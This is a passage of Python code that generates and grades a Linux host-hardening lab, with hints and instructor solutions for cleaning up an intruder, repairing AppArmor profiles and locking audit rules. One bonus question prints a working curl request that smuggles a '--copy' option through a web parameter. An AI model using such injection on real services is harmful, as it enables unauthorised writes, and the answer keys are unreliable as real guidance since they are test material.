            description=tr("""
Section @@ref:intrusion@@. On `breach`, the intruder can still come back. Clean the machine:

1. remove the program that they installed and what starts it, and stop it;
2. remove their key from the account where they put it;
3. close the way to root;
4. lock the account that they used (its password is known; its files belong to a colleague, keep them).

Everything else stays: the changes of `{keeper}`, the keys of the others, the accounts.
""").format(keeper=d.keeper)
            + hint(tr("""
**Hint 1.** The answers of the question above name the files. Take the report of AIDE and decide, for each line, whether it stays.
"""))
            + hint(tr("""
**Hint 2.**

- `systemctl disable --now NAME` first, then remove its file and the program, then `systemctl daemon-reload`.
- In `authorized_keys` there is one key per line. `ssh-keygen -lf FILE` shows them, `ausearch` who added a line.
- `sudo -l -U ACCOUNT` says what `sudo` allows, `find / -xdev -perm -4000` lists the setuid programs (`ls -l`: a recent one, in a place where
  Debian installs nothing).
- `usermod -L`.
"""), level=2)
            + hint(tr("""
**Hint 3.** The service is the one whose file is new in the report of AIDE. The key to remove is the last line of the
`authorized_keys` that changed that night; its comment lies, on purpose. The way to root is in `{place}`.
""").format(place="/etc/sudoers.d" if d.way == SUDO_RULE else "/usr/local/bin"), level=3)
            + instructor(tr("""
**Solution.**

```
{commands}
```
""").format(commands=solve_breach(d).replace(" 2> /dev/null || true", "").rstrip("\n"))),
        )
        found = parse_snapshot(breach("files"))
        blobs = [word for word in breach("keys").split() if len(word) > 40]
        program_gone = d.backdoor_path not in found and breach("running").strip() == "0"
        # the file removed, or the unit masked (a link to /dev/null)
        unit_gone = ((d.unit_path not in found or "LoadState=masked" in breach("unit"))
                     and "ActiveState=" in breach("unit") and "ActiveState=active" not in breach("unit"))
        key_gone = public_key_blob(d.keeper_public) in blobs and public_key_blob(d.intruder_public) not in blobs
        if d.way == SUDO_RULE:
            closed_way = d.stolen in breach("sudo") and d.way_tool not in breach("sudo") and "(root)" not in breach("sudo")
        else:
            closed_way = bool(breach("accounts")) and (hole not in found or not found[hole].mode & 0o4000)
        secret = breach("shadow").strip()
        locked = secret.startswith(("!", "*"))
        all_kept = (all(path in found and found[path].sha256 == _sha(text) for path, text in keeper_files.items())
                    and set(d.people) <= set(breach("accounts").split()))
        self._element("clean_program", 2, part5, program_gone and bool(breach("accounts")), tr("the program is gone, and does not run"))
        self._element("clean_service", 2, part5, unit_gone, tr("nothing starts it any more"))
        self._element("clean_key", 2, part5, key_gone, tr("the key of the intruder is gone, that of the administrator is still there"))
        self._element("clean_way", 2, part5, closed_way, tr("the way to root is closed"))
        self._element("clean_account", 1, part5, locked, tr("the account is locked"))
        self._element("clean_kept", 1, part5, all_kept and program_gone and unit_gone and key_gone and closed_way and locked,
                      tr("the machine is clean, and what the administrator did is still there"))

        # =====================================================================
        # Part 6
        # =====================================================================
        part6 = self.add_grade_part(no_tr("part6"), tr("Part 6 - A profile that refuses too much"))
        self.question_dummy(
            section=self.section(0),
            title=tr("A service stopped by its own profile"),
            hash="98c5e1a40f7d3b26",
            description=tr("""
Sections @@ref:apparmor@@ and @@ref:profile@@. On `refused`, the service `{name}` does the same work as that of part 2 (page,
documents, notes, summary; `{conf}` has its port and its directories). Its profile, `{profile}`, was written for an older version, on
another machine. Since then the service moved, and somebody added a line. **Three things** are wrong, and the service does not
do its work.

Repair the profile, without making it wider than the service needs:

- `GET /`, `GET /document?name={document}`, `GET /document?name={deep}`, the notes and `GET /summary?of={document}` must work;
- the profile stays in *enforce* mode, now and after a boot;
- the attacks of part 2 must still fail: `Ux`, `/** rw` or a profile removed are not repairs.
""").format(name=stopped.name, conf=stopped.conf, profile=stopped.profile, document=stopped_document[0], deep=stopped_deep[0])
            + hint(tr("""
**Hint 1.** A refusal is a line of `/var/log/audit/audit.log` with `apparmor="DENIED"`. Make the service do one thing, read the
last line, repair, load the profile again, start the service again, go on with the next one. A refusal without a line has its
reason too: section @@ref:apparmor@@.
"""))
            + hint(tr("""
**Hint 2.**

- `systemctl status {name}` first: if it does not run, begin there. The line of the log may have `capname=` instead of `name=`.
- Compare the directories of `{conf}` with those of the profile.
- `*` and `**`; `r` and `rix` (section @@ref:apparmor@@).
- A rule allows what is refused all the same, and the log is silent? A `deny` wins, and the profile includes another file.
""").format(name=stopped.name, conf=stopped.conf), level=2)
            + hint(tr("""
**Hint 3.** On this machine:

{faults}
""").format(faults="\n".join(f"- {_fault_text(d, fault)}" for fault in d.faults)), level=3)
            + instructor(tr("""
**Solution.** The faults of this project: {faults}. The whole profile, repaired:

```
{profile}
```

The file `/etc/apparmor.d/local/{local}` must hold no `deny`. Then `apparmor_parser -r {file}` and `systemctl restart {name}`.
""").format(faults=", ".join(d.faults), profile=hs.render_profile(stopped).rstrip("\n"), local=stopped.profile.rsplit("/", 1)[1],
            file=stopped.profile, name=stopped.name)),
        )
        needed = {hs.CAPABILITY: ("page",), hs.DENIED: ("page",), hs.MOVED: ("note",), hs.HELPER: ("summary",), hs.DEPTH: ("deep",)}
        caged = repaired.confined and not repaired.open
        for number, fault in enumerate(d.faults, 1):
            running = repaired.running if fault == hs.CAPABILITY else set(needed[fault]) <= repaired.works
            self._element(f"fault{number}", 4, part6, caged and running, _fault_element(fault))
        self._element("still_caged", 2, part6, caged and repaired.lasting and {"page", "document", "deep", "note", "summary"} <= repaired.works,
                      tr("everything works, the profile is still in enforce mode after a boot, and the attacks still fail"))

        # =====================================================================
        # Bonuses
        # =====================================================================
        bonus_remote = self.add_grade_part(no_tr("bonus_remote"), tr("Bonus - The log somewhere else"))
        self.question_dummy(
            section=self.section(0),
            title=tr("Bonus: the audit log on another machine"),
            hash="b7204fe6913cd85a",
            description=tr("""
Whoever becomes root on `audit` can erase its log. Send each event to `vault` as well, at the moment it is written:

1. on `vault`, `auditd` receives the events of other machines on the TCP port **{port}** (`tcp_listen_port` of `auditd.conf(5)`);
2. on `audit`, the plugin `au-remote` of `auditd` sends them there (`/etc/audit/plugins.d/au-remote.conf`, then
   `/etc/audit/audisp-remote.conf`).

Try it: `auditctl -m hello` on `audit`, then `ausearch -m USER -ts recent` on `vault`.
""").format(port=d.remote_port)
            + hint(tr("""
**Hint 1.** One setting on `vault`; on `audit`, one to switch the plugin on, and two to say where to send. `systemctl restart auditd` on both.
"""))
            + hint(tr("""
**Hint 2.** On `vault`, `ss -ltn` must show the port. On `audit`, `journalctl -u auditd` and `systemctl status auditd` tell whether the
plugin is connected. The plugin tries when `auditd` starts: `vault` first.
"""), level=2)
            + hint(tr("""
**Hint 3.** On `audit`: `active = yes` in the first file, `remote_server = vault` and `port = {port}` in the second one. On `vault`,
the line `tcp_listen_port` is in `/etc/audit/auditd.conf`, in a comment.
""").format(port=d.remote_port), level=3)
            + instructor(tr("""
**Solution.** On `vault`:

```
{vault}
```

On `audit`:

```
{audit}
```
""").format(vault=solve_remote_vault(d).rstrip("\n"), audit=solve_remote_audit(d).rstrip("\n"))),
        )
        sent = audit("sent").strip()
        self._element("vault_listens", 2, bonus_remote, "auditd" in vault("listen"), tr("auditd of vault listens on the port"), bonus=True)
        self._element("events_arrive", 4, bonus_remote, sent.startswith(REMOTE_MARK) and sent in vault("log").split(),
                      tr("an event of audit is in the log of vault a moment later"), bonus=True)

        bonus_nightly = self.add_grade_part(no_tr("bonus_nightly"), tr("Bonus - A check every night"))
        self.question_dummy(
            section=self.section(0),
            title=tr("Bonus: a check every night"),
            hash="4a1ce870d2b95f63",
            description=tr("""
After part 3. On `integrity`, a timer of systemd, `{timer}.timer`, starts every night at **{at}** the service `{timer}.service`, which:

1. brings the reference of `vault` (`{copy}`), without keeping it: it is brought again at each check;
2. compares the machine with this one, not with the reference of the machine;
3. writes the report of AIDE in `{log}`, in place of that of the night before.

The evaluation starts the service itself, and looks at the report.
""").format(timer=NIGHTLY, at=d.nightly, copy=VAULT_REFERENCE, log=NIGHTLY_LOG)
            + hint(tr("""
**Hint 1.** A script, a `.service` file with `Type=oneshot` that runs it, a `.timer` file with the time. The two units have the same name, so
the timer needs no more to find its service. The commands of the script are those of part 3.
"""))
            + hint(tr("""
**Hint 2.**

- In the script: `scp` with the key of `admin`, a copy of the configuration whose `database_in` names what was brought (`sed`), the check.
- `OnCalendar=*-*-* HH:MM:SS`; `systemd-analyze calendar '...'` tells the next time.
- `systemctl daemon-reload`, then **enable the timer**, not the service: `systemctl enable --now {timer}.timer`.
""").format(timer=NIGHTLY), level=2)
            + hint(tr("""
**Hint 3.** The timer:

```
[Timer]
OnCalendar=*-*-* {at}:00

[Install]
WantedBy=timers.target
```

and the middle of the script, where `$t` is a directory made by `mktemp -d`:

```
sed "s,^database_in=.*,database_in=file:$t/aide.db," {conf} > $t/aide.conf
aide --config $t/aide.conf --check > {log}
```
""").format(at=d.nightly, conf=AIDE_CONF, log=NIGHTLY_LOG), level=3)
            + instructor(tr("""
**Solution.** Three files, and the timer enabled:

```
{commands}
```
""").format(commands=_shown(solve_nightly(d)))),
        )
        window = re.findall(r"^\d{10}$", integrity("nightly"), re.M)
        logins = [float(line.split()[0]) for line in vault("logins").splitlines() if re.match(r"\d+\.\d+ ", line)]
        brought = len(window) == 2 and any(int(window[0]) - 1 <= when <= int(window[1]) + 2 for when in logins)
        timer = integrity("timer")
        self._element("timer", 1, bonus_nightly, "ActiveState=active" in timer and "UnitFileState=enabled" in timer
                      and re.search(rf"OnCalendar=\*-\*-\* {d.nightly}:00 ", timer) is not None, tr("the timer starts at each boot, for this time"), bonus=True)
        self._element("nightly_check", 3, bonus_nightly,
                      brought and reference_is_sound(d, there) and _reference_in_report(integrity("nightly"), vault("reference_hash")),
                      tr("the check brings the reference of vault, uses it, and leaves its report"), bonus=True)

        bonus_helper = self.add_grade_part(no_tr("bonus_helper"), tr("Bonus - A smaller cage inside the cage"))
        self.question_dummy(
            section=self.section(0),
            title=tr("Bonus: a profile for the helper"),
            hash="d85f03b1c69e274a",
            description=tr("""
After part 2. On `confine`, the helper program has an option that the service never uses, `--copy`. Through the flaw of `/summary`, an attacker can
use it to write in the notes, since the helper has all the rights of the service:

```
curl 'http://127.0.0.1:{port}/summary?of={document}%20--copy%20{notes}/planted'
```

Give the helper a profile **of its own**, which can read the documents and write nothing. The service keeps all its functions, notes included.
""").format(port=web.port, document=web_document[0], notes=web.notes_dir)
            + hint(tr("""
**Hint 1.** Section @@ref:apparmor@@: which letter, in place of `ix`, starts a program under another profile? This profile may be in
the same file.
"""))
            + hint(tr("""
**Hint 2.** `Cx -> helper` in the rule of the helper, and a block `profile helper {{ ... }}` inside the braces of the profile. The
child has nothing of its parent: it needs its own abstraction, its script, its shell, its tools and the documents. A `Segmentation
fault`? The child begins with its shell, which it must be able to read. The shell of the service itself still needs its `ix`.
""").format(), level=2)
            + hint(tr("""
**Hint 3.** In place of the rule of the helper:

```
  {helper} Cx -> helper,

  profile helper {{
    include <abstractions/base>
    {helper} r,
    /usr/bin/dash rix,
    {documents}/** r,
  }}
```

The tools of the helper are left to you: move their rules here.
""").format(helper=web.helper_path, documents=web.documents), level=3)
            + instructor(tr("""
**Solution.** `{file}`:

```
{profile}
```

Then `apparmor_parser -r {file}` and `systemctl restart {name}`.
""").format(file=web.profile, profile=hs.render_profile(web, helper_profile=True).rstrip("\n"), name=web.name)),
        )
        self._element("helper", 4, bonus_helper, {"page", "note", "summary"} <= works and "copy" not in confined.open,
                      tr("the helper still makes its summaries, and can no longer write"), bonus=True)

        bonus_locked = self.add_grade_part(no_tr("bonus_locked"), tr("Bonus - Rules that root cannot change"))
        self.question_dummy(
            section=self.section(0),
            title=tr("Bonus: rules that root cannot change"),
            hash="3f9b64d7a51c0e82",
            description=tr("""
After the first question of part 1. On `audit`, an intruder who becomes root begins with `auditctl -D`. Lock the rules in the kernel: nobody can change them
any more **until the next boot**, which loads and locks them again.

Do it last: a rule with a mistake is then repaired in its file, and with a `reboot`.
""")
            + hint(tr("""
**Hint 1.** It is one more line, in a file of `/etc/audit/rules.d`. Look for *lock* in `auditctl(8)`.
"""))
            + hint(tr("""
**Hint 2.** What would be loaded after this line is refused. `augenrules` puts it at the end by itself, whatever the file it is in; if you
load the rules another way, it must be the last one.
"""), level=2)
            + hint(tr("""
**Hint 3.** The line is `-e 2`; load the files again with `augenrules --load`. `auditctl -s` then shows `enabled 2`, and `auditctl -D` is refused.
"""), level=3)
            + instructor(tr("""
**Solution.**

```
echo '-e 2' > {file}
augenrules --load
```
""").format(file=LOCK_FILE)),
        )
        self._element("locked", 3, bonus_locked, all(loaded.values()) and all(kept.values()) and kept_rules.enabled == 2
                      and audit_rules.parse_status(audit("status")).get("enabled") == "2",
                      tr("the three rules are locked, now and after a boot"), bonus=True)


def _some_documents(d, service: hs.Service) -> Tuple[Tuple[str, str], Tuple[str, str]]:
    """A document of a service, and the one that is in a directory below."""
    given = documents(d, service)
    deep = next(name for name in given if "/" in name)
    first = next(iter(given))
    return (first, given[first]), (deep, given[deep])


def _shown(script: str) -> str:
    """A script of the solutions as a student types it: the files that it writes in clear."""
    def file(found) -> str:
        path, text = found[2], base64.b64decode(found[1]).decode().rstrip("\n")
        return f"cat > {path} <<'EOF'\n{text}\nEOF\n" + (f"chmod {found[3]} {path}\n" if found[3] != "644" else "")

    text = re.sub(r"mkdir -p \S+\necho (\S+) \| base64 -d > (\S+)\nchmod (\d+) \S+\nchown \S+ \S+\n", file, script)
    return text.replace(" 2> /dev/null || systemctl start auditd", "").rstrip("\n")


def _table(d):
    """The lines of the table of the policy."""
    lines = no_tr("")
    for test in d.findings:
        lines = lines + no_tr(f"| `{test}` | ") + policy(d, test) + no_tr(" |\n")
    return lines


def _fault_text(d, fault: str) -> str:
    """A fault of the profile of part 6, for the last hint."""
    service = d.stopped_service
    return {
        hs.CAPABILITY: f"`capability net_bind_service,` (port {service.port})",
        hs.MOVED: f"`{d.old_notes}/*` → `{service.notes_dir}/*`",
        hs.HELPER: f"`{service.helper_path} r,` → `rix`",
        hs.DEPTH: f"`{service.documents}/* r,` → `/**`",
        hs.DENIED: f"`deny`: `/etc/apparmor.d/local/{service.profile.rsplit('/', 1)[1]}`",
    }[fault]


def _fault_element(fault: str):
    return {
        hs.CAPABILITY: tr("the service listens on its port, still in its cage"),
        hs.MOVED: tr("the notes work, still in its cage"),
        hs.HELPER: tr("the summaries work, still in its cage"),
        hs.DEPTH: tr("the documents of the directories below are sent, still in its cage"),
        hs.DENIED: tr("the page is sent, still in its cage"),
    }[fault]


def _reference_in_report(report: str, digest: str) -> bool:
    """Whether a report of AIDE was made with the reference that has this SHA-256 (hexadecimal, once uncompressed): the
    report ends with the hashes of the reference, each one on several lines."""
    words = digest.split()
    if not words or not re.fullmatch("[0-9a-f]{64}", words[0]):
        return False
    return base64.b64encode(bytes.fromhex(words[0])).decode() in re.sub(r"\s+", "", report)


_TRANSLATIONS = {'fr': {
    "A host that watches itself: audit, AppArmor, file integrity": "Un hôte qui se surveille lui-même : audit, AppArmor, intégrité des fichiers",
    "**Contents**\n": """**Sommaire**
""",
    "What a host can say about itself": "Ce qu'un hôte peut dire de lui-même",
    """

A firewall and good passwords keep people out. This lab is about what comes next: a program has a flaw, or an account was
stolen, and somebody **is** on the machine. Four tools of any Linux system answer four questions:

| question | tool | what it does |
|----------|------|--------------|
| who did what, and when? | **auditd** | the kernel records the system calls that rules describe |
| what may this program touch? | **AppArmor** | the kernel refuses what the profile of the program does not allow |
| which files changed? | **AIDE** | compares the files with a reference made when all was well |
| what is badly set? | **Lynis** | reads the settings and suggests repairs |

None of them stops everything, and root can switch each of them off. Two habits make them useful all the same: keep what
they produce **somewhere else** (a log or a reference that stays on the machine belongs to whoever becomes root there), and
**look at it**.
""": """

Un pare-feu et de bons mots de passe empêchent d'entrer. Ce TP porte sur la suite : un programme a une faille, ou un compte a
été volé, et quelqu'un **est** sur la machine. Quatre outils, présents sur tout système Linux, répondent à quatre questions :

| question | outil | ce qu'il fait |
|----------|-------|---------------|
| qui a fait quoi, et quand ? | **auditd** | le noyau enregistre les appels système que des règles décrivent |
| à quoi ce programme peut-il toucher ? | **AppArmor** | le noyau refuse ce que le profil du programme ne permet pas |
| quels fichiers ont changé ? | **AIDE** | compare les fichiers à une référence faite quand tout allait bien |
| qu'est-ce qui est mal réglé ? | **Lynis** | lit les réglages et propose des corrections |

Aucun n'arrête tout, et root peut désactiver chacun d'eux. Deux habitudes les rendent utiles malgré cela : garder **ailleurs**
ce qu'ils produisent (un journal ou une référence qui reste sur la machine appartient à celui qui y devient root), et
**le lire**.
""",
    "The audit: who is who": "L'audit : qui est qui",
    """

The kernel writes an event when a system call matches a rule; the daemon `auditd` stores it in `/var/log/audit/audit.log`.
Each event tells who made the call, with several identities:

| field | meaning |
|-------|---------|
| `auid` | the account that **logged in** (*audit uid*, or *login uid*). It never changes afterwards, not even through `sudo` or `su` |
| `uid` | the account that the process runs as |
| `euid` | the one whose rights it has (*effective*): 0 in a program that is setuid root, whoever started it |
| `ses` | the number of the session, the same from the login to the logout |

If `carol` logs in and types `sudo cat /etc/shadow`, the program `cat` has `uid=0`, `euid=0` and still `auid=` the number of
`carol`. That is what makes the audit worth more than a list of commands.

A service was started by no login: its `auid` is **unset**, which is written `unset`, `-1` or `4294967295` (the largest
number of 32 bits, hence *greater* than any other). Accounts of people have numbers from 1000 on (`UID_MIN` of
`/etc/login.defs`), so "a person" is written with two conditions:

```
-F auid>=1000 -F auid!=unset
```
""": """

Le noyau écrit un événement quand un appel système correspond à une règle ; le démon `auditd` le range dans
`/var/log/audit/audit.log`. Chaque événement dit qui a fait l'appel, avec plusieurs identités :

| champ | signification |
|-------|---------------|
| `auid` | le compte qui **s'est connecté** (*audit uid*, ou *login uid*). Il ne change plus ensuite, même avec `sudo` ou `su` |
| `uid` | le compte sous lequel le processus s'exécute |
| `euid` | celui dont il a les droits (*effective*) : 0 dans un programme setuid root, quel que soit celui qui l'a lancé |
| `ses` | le numéro de la session, le même de la connexion à la déconnexion |

Si `carol` se connecte et tape `sudo cat /etc/shadow`, le programme `cat` a `uid=0`, `euid=0` et toujours, dans `auid=`, le numéro
de `carol`. C'est ce qui donne à l'audit plus de valeur qu'à une liste de commandes.

Un service n'a été lancé par aucune connexion : son `auid` n'est **pas défini**, ce qui s'écrit `unset`, `-1` ou `4294967295` (le
plus grand nombre de 32 bits, donc *plus grand* que tous les autres). Les comptes des personnes ont des numéros à partir de 1000
(`UID_MIN` de `/etc/login.defs`) : « une personne » s'écrit donc avec deux conditions :

```
-F auid>=1000 -F auid!=unset
```
""",
    "Writing audit rules": "Écrire des règles d'audit",
    """

A rule of system calls has a list and an action (`-a always,exit`), conditions that must **all** hold (`-F`), system calls
(`-S`) and a key (`-k`), a word of your choice that finds the events again:

```
-a always,exit -F arch=b64 -S execve,execveat -F euid=33 -k web-programs
-a always,exit -F arch=b64 -F dir=/srv/www -F perm=wa -F auid>=1000 -F auid!=unset -k web-by-hand
-a always,exit -F arch=b64 -F path=/etc/fstab -F perm=wa -k mounts
```

- `execve` and `execveat` are the calls that **start a program**;
- `path=` is one file, `dir=` a directory with all that is below it;
- `perm=` chooses the accesses: `r` read, `w` write (creating, renaming and deleting too), `x` execute, `a` attributes (owner,
  rights);
- `arch=b64`: the numbers of the calls depend on the architecture. Put it first.

A **watch** is a short form for a path, without other conditions: `-w /etc/fstab -p wa -k mounts` is the third rule above. It
works for a directory as well.

The kernel reads the rules in order and stops at the **first one that matches**. A `-a never,exit` rule placed before another
one makes an exception.

**Trying**: type `auditctl` followed by the rule (quotes around `>`: `-F 'auid>=1000'`). `auditctl -l` lists the rules
in the kernel, in its own spelling (`-1` for `unset`, the calls that `perm=` stands for); `auditctl -D` removes them all.
These rules are gone at the next boot.

**Keeping**: write the rules, without the word `auditctl` and without quotes, in a file of `/etc/audit/rules.d` whose name
ends with `.rules`. `augenrules --load` puts all these files together, in the order of their names, in
`/etc/audit/audit.rules`, and loads the result; the boot does the same. Never write in `audit.rules` itself.

**The log** is ruled by `/etc/audit/auditd.conf`: `max_log_file` is the size of a file in MiB, `num_logs` how many files are
kept, `max_log_file_action = ROTATE` what happens when one is full. `systemctl restart auditd` applies the change.
""": """

Une règle d'appels système a une liste et une action (`-a always,exit`), des conditions qui doivent être **toutes** vraies (`-F`),
des appels système (`-S`) et une clé (`-k`), un mot de votre choix qui permet de retrouver les événements :

```
-a always,exit -F arch=b64 -S execve,execveat -F euid=33 -k web-programs
-a always,exit -F arch=b64 -F dir=/srv/www -F perm=wa -F auid>=1000 -F auid!=unset -k web-by-hand
-a always,exit -F arch=b64 -F path=/etc/fstab -F perm=wa -k mounts
```

- `execve` et `execveat` sont les appels qui **lancent un programme** ;
- `path=` désigne un seul fichier, `dir=` un répertoire avec tout ce qu'il contient, à toute profondeur ;
- `perm=` choisit les accès : `r` lire, `w` écrire (créer, renommer et supprimer aussi), `x` exécuter, `a` changer les attributs
  (propriétaire, droits) ;
- `arch=b64` : les numéros des appels dépendent de l'architecture. Mettez cette condition en premier.

Une **surveillance** (*watch*) est une forme courte pour un chemin, sans autre condition : `-w /etc/fstab -p wa -k mounts` est la
troisième règle ci-dessus. Elle fonctionne aussi pour un répertoire.

Le noyau lit les règles dans l'ordre et s'arrête à la **première qui correspond**. Une règle `-a never,exit` placée avant une
autre fait une exception.

**Essayer** : tapez `auditctl` suivi de la règle (avec des apostrophes autour de `>` : `-F 'auid>=1000'`). `auditctl -l` liste les
règles du noyau, écrites à sa façon (`-1` pour `unset`, les appels que `perm=` représente) ; `auditctl -D` les supprime toutes.
Ces règles disparaissent au démarrage suivant.

**Conserver** : écrivez les règles, sans le mot `auditctl` ni les apostrophes, dans un fichier de `/etc/audit/rules.d` dont le nom
se termine par `.rules`. `augenrules --load` réunit tous ces fichiers, dans l'ordre de leurs noms, dans
`/etc/audit/audit.rules`, et charge le résultat ; le démarrage fait de même. N'écrivez jamais dans `audit.rules` lui-même.

**Le journal** est réglé par `/etc/audit/auditd.conf` : `max_log_file` est la taille d'un fichier en Mio, `num_logs` le nombre de
fichiers conservés, `max_log_file_action = ROTATE` ce qui se passe quand l'un d'eux est plein. `systemctl restart auditd` applique
le changement.
""",
    "Reading the audit log": "Lire le journal d'audit",
    """

An event has several lines (*records*) with the same number: `SYSCALL` (who, which program, which key), `EXECVE` (the words of
the command), `CWD`, `PATH` (the files), `PROCTITLE`. `ausearch` puts them together:

```
ausearch -i -k mounts                       # by key; -i turns numbers into names
ausearch -i -k mounts -ts today             # since midnight; or: -ts recent (10 minutes), -ts 02/14/2027 08:30:00
ausearch -i -ua carol                       # an account, in any of its identities
ausearch -i -m USER_LOGIN -sv yes           # logins that succeeded; -sv no: those that failed
ausearch -i --session 12                    # all that a session did
ausearch -i -if /tmp/other.log -k mounts    # another file than the log of the machine
```

In a `SYSCALL` record, `exe=` is the full path of the program that made the call, `comm=` its short name. A file that is
changed may appear under its name with `nametype=CREATE`: many programs write a new file and rename it.

`aureport` makes tables: `aureport -l -i` (logins), `aureport -x --summary` (programs), `aureport -f -i` (files), `aureport -k
--summary` (keys). It takes `-if FILE` too. Add `--failed` or `--success`.

The times are those of the machine. Here every machine is in UTC.
""": """

Un événement a plusieurs lignes (des *enregistrements*) qui portent le même numéro : `SYSCALL` (qui, quel programme, quelle clé),
`EXECVE` (les mots de la commande), `CWD`, `PATH` (les fichiers), `PROCTITLE`. `ausearch` les réunit :

```
ausearch -i -k mounts                       # par clé ; -i remplace les numéros par des noms
ausearch -i -k mounts -ts today             # depuis minuit ; ou : -ts recent (10 minutes), -ts 02/14/2027 08:30:00
ausearch -i -ua carol                       # un compte, dans n'importe laquelle de ses identités
ausearch -i -m USER_LOGIN -sv yes           # les connexions réussies ; -sv no : celles qui ont échoué
ausearch -i --session 12                    # tout ce qu'une session a fait
ausearch -i -if /tmp/other.log -k mounts    # un autre fichier que le journal de la machine
```

Dans un enregistrement `SYSCALL`, `exe=` est le chemin complet du programme qui a fait l'appel, `comm=` son nom court. Un fichier
modifié peut apparaître sous son nom avec `nametype=CREATE` : beaucoup de programmes écrivent un nouveau fichier, puis le renomment.

`aureport` fait des tableaux : `aureport -l -i` (connexions), `aureport -x --summary` (programmes), `aureport -f -i` (fichiers),
`aureport -k --summary` (clés). Il accepte aussi `-if FICHIER`. Ajoutez `--failed` ou `--success`.

Les heures sont celles de la machine. Ici, toutes les machines sont en UTC.
""",
    "AppArmor: what a program may touch": "AppArmor : à quoi un programme peut toucher",
    """

The rights of files depend on the **account**: a web service may read all that its account may read, `/etc/passwd` and the
badly protected files of others included. A **profile** of AppArmor depends on the **program**: it lists what this program may
do, and the kernel refuses the rest, root included. Both checks apply: a profile never gives a right that the account does not
have.

A profile is a text file of `/etc/apparmor.d`, named by habit after the path of the program, with dots:

```
abi <abi/4.0>,
include <tunables/global>

/usr/local/bin/thermo {
  include <abstractions/base>            # what nearly every program needs: the C library...
  include <abstractions/python>          # a program in Python

  network inet stream,                   # TCP over IPv4
  capability net_bind_service,           # a port below 1024

  /usr/local/bin/thermo r,               # a script is read by its interpreter
  /etc/thermo.conf r,
  /srv/thermo/pages/** r,
  owner /var/lib/thermo/* rw,
  /usr/bin/dash ix,
  include if exists <local/usr.local.bin.thermo>
}
```

- `r` read, `w` write, `a` append only, `k` lock, `m` map a library; `owner`: only files that belong to the account.
- `*` is any text **without** `/`, `**` any text **with** it: `/srv/thermo/pages/*` leaves out the files of the directories below.
- **Starting another program** needs a letter that says under which profile it runs: `ix` (*inherit*) under this same profile,
  `Px` under the profile of its own, `Cx` under a *child* profile written inside this one, `Ux` under none: `Ux` opens the cage.
  A shell script needs `rix`: its interpreter reads it. A profile must also be able to **read** the program it begins with; for a
  script with a profile of its own, this is the interpreter (`/usr/bin/dash rix`), else it dies with `Segmentation fault`.
- Rules end with a comma. `deny` refuses, and **wins** over every rule that allows. What it refuses is **not in the log**, unless one
  writes `audit deny`.
- The files of `/etc/apparmor.d/local` hold additions of the site; the profile includes them.

**The modes**: in *enforce*, what is not allowed is refused; in *complain*, all is allowed and what is missing is written in the
log. `aa-status` shows the profiles, and the processes of each.

| | |
|---|---|
| load a profile, or load it again after a change | `apparmor_parser -r /etc/apparmor.d/usr.local.bin.thermo` |
| change the mode | `aa-complain FILE`, `aa-enforce FILE` |
| remove from the kernel | `apparmor_parser -R FILE` |
| load every profile at each boot | `systemctl enable apparmor` |
| the profile of a process | `cat /proc/PID/attr/current`, `ps -eZ` |

A profile applies to the programs **started after it was loaded**: start the service again.
""": """

Les droits des fichiers dépendent du **compte** : un service web peut lire tout ce que son compte peut lire, y compris
`/etc/passwd` et les fichiers mal protégés des autres. Un **profil** d'AppArmor dépend du **programme** : il liste ce que ce
programme peut faire, et le noyau refuse le reste, même à root. Les deux contrôles s'appliquent : un profil ne donne jamais un
droit que le compte n'a pas.

Un profil est un fichier texte de `/etc/apparmor.d`, nommé par habitude d'après le chemin du programme, avec des points :

```
abi <abi/4.0>,
include <tunables/global>

/usr/local/bin/thermo {
  include <abstractions/base>            # ce dont presque tout programme a besoin : la bibliothèque C...
  include <abstractions/python>          # un programme en Python

  network inet stream,                   # TCP sur IPv4
  capability net_bind_service,           # un port inférieur à 1024

  /usr/local/bin/thermo r,               # un script est lu par son interpréteur
  /etc/thermo.conf r,
  /srv/thermo/pages/** r,
  owner /var/lib/thermo/* rw,
  /usr/bin/dash ix,
  include if exists <local/usr.local.bin.thermo>
}
```

- `r` lire, `w` écrire, `a` ajouter à la fin seulement, `k` verrouiller, `m` charger une bibliothèque ; `owner` : seulement les
  fichiers qui appartiennent au compte.
- `*` est un texte quelconque **sans** `/`, `**` un texte quelconque **avec** : `/srv/thermo/pages/*` écarte les fichiers des
  sous-répertoires.
- **Lancer un autre programme** demande une lettre qui dit sous quel profil il s'exécute : `ix` (*inherit*) sous ce même profil,
  `Px` sous son propre profil, `Cx` sous un profil *enfant* écrit à l'intérieur de celui-ci, `Ux` sous aucun : `Ux` ouvre la cage.
  Un script shell a besoin de `rix` : son interpréteur le lit. Un profil doit aussi pouvoir **lire** le programme par lequel il
  commence ; pour un script qui a son propre profil, c'est l'interpréteur (`/usr/bin/dash rix`), sinon il meurt avec
  `Segmentation fault`.
- Les règles se terminent par une virgule. `deny` refuse, et **l'emporte** sur toutes les règles qui autorisent. Ce qu'il refuse
  n'est **pas dans le journal**, sauf si l'on écrit `audit deny`.
- Les fichiers de `/etc/apparmor.d/local` contiennent les ajouts du site ; le profil les inclut.

**Les modes** : en *enforce*, ce qui n'est pas autorisé est refusé ; en *complain*, tout est autorisé et ce qui manque est écrit
dans le journal. `aa-status` montre les profils, et les processus de chacun.

| | |
|---|---|
| charger un profil, ou le recharger après une modification | `apparmor_parser -r /etc/apparmor.d/usr.local.bin.thermo` |
| changer de mode | `aa-complain FICHIER`, `aa-enforce FICHIER` |
| retirer du noyau | `apparmor_parser -R FICHIER` |
| charger tous les profils à chaque démarrage | `systemctl enable apparmor` |
| le profil d'un processus | `cat /proc/PID/attr/current`, `ps -eZ` |

Un profil s'applique aux programmes **lancés après son chargement** : redémarrez le service.
""",
    "Writing a profile, step by step": "Écrire un profil, étape par étape",
    """

1. `aa-autodep /usr/local/bin/thermo` writes a first, nearly empty profile in *complain* mode (or write the file yourself, with
   `flags=(complain)` before the brace).
2. Start the service again and make it do **everything** it does in a normal day: each page, each program it starts.
3. Read what was missing. With auditd at work, the messages of AppArmor are in its log:

```
grep 'apparmor="ALLOWED"' /var/log/audit/audit.log      # complain: allowed, would be refused
grep 'apparmor="DENIED"' /var/log/audit/audit.log       # enforce: refused
```

4. Add the rules: by hand, or with `aa-logprof`, which reads the log and asks about each message. The letter between parentheses is the
   key to press (`h` = `ix`, `a` = allow the proposal in brackets, `d` = deny, `s` = save), a number chooses another proposal.
   **Read before you press**: the first proposal is often an *abstraction* made for another kind of program, much wider than what you need;
   take the line with the path, and replace a file by its directory in the profile afterwards. For the network it proposes the
   ports of one connection: write `network inet stream,` yourself.
